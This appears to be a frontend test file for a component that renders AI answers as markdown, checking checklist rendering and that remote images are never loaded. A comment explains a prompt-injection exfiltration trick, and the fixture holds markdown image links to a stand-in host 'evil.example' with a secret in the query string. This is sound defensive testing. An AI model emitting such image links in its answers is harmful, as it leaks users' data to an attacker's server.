import { cleanup, render, screen } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";
import AiMarkdown from "./ai-markdown";

vi.mock("@tanstack/react-router", () => ({ useNavigate: () => vi.fn() }));

afterEach(() => cleanup());

describe("AiMarkdown checklists", () => {
  it("renders [ ] and [x] items as checkboxes, not raw brackets", () => {
    const { container } = render(
      <AiMarkdown
        text={
          "## Steps\n\n- [ ] Write the brief\n- [x] Book the room\n- Plain point"
        }
      />,
    );

    const boxes = screen.getAllByRole("checkbox");
    expect(boxes).toHaveLength(2);
    expect(boxes[0]).not.toBeChecked();
    expect(boxes[1]).toBeChecked();
    expect(boxes[0]).toBeDisabled();
    expect(container.textContent).not.toContain("[ ]");
    expect(container.textContent).not.toContain("[x]");
    expect(screen.getByText("Write the brief")).toBeInTheDocument();
    expect(screen.getByText("Plain point")).toBeInTheDocument();
  });

  it("keeps brackets that are not a leading checkbox", () => {
    const { container } = render(
      <AiMarkdown text={"- Use [x] as a marker\n\n[ ] not in a list"} />,
    );
    expect(screen.queryByRole("checkbox")).toBeNull();
    expect(container.textContent).toContain("Use [x] as a marker");
    expect(container.textContent).toContain("[ ] not in a list");
  });

  it("handles loose lists, where items wrap their text in paragraphs", () => {
    render(<AiMarkdown text={"- [ ] First\n\n- [X] Second"} />);
    const boxes = screen.getAllByRole("checkbox");
    expect(boxes.map((box) => (box as HTMLInputElement).checked)).toEqual([
      false,
      true,
    ]);
  });
});

// An answer can carry text an attacker planted in a task, page or email.
// A remote image would load as soon as the answer shows, sending whatever
// its address holds to someone else's server (the 2025 "EchoLeak" trick).
describe("AiMarkdown images", () => {
  const leaky = [
    "Here you go ![status](https://evil.example/p.png?d=SECRET)",
    "",
    "And again ![ref][1]",
    "",
    "[1]: https://evil.example/q.png?d=SECRET",
  ].join("\n");

  it.each([false, true])(
    "never loads a remote image (safeLinks %s), showing its description",
    (safeLinks) => {
      const { container } = render(
        <AiMarkdown text={leaky} safeLinks={safeLinks} />,
      );
      expect(container.querySelector("img")).toBeNull();
      expect(container.innerHTML).not.toContain("evil.example");
      expect(screen.getByText("status")).toBeTruthy();
      expect(screen.getByText("ref")).toBeTruthy();
    },
  );
});
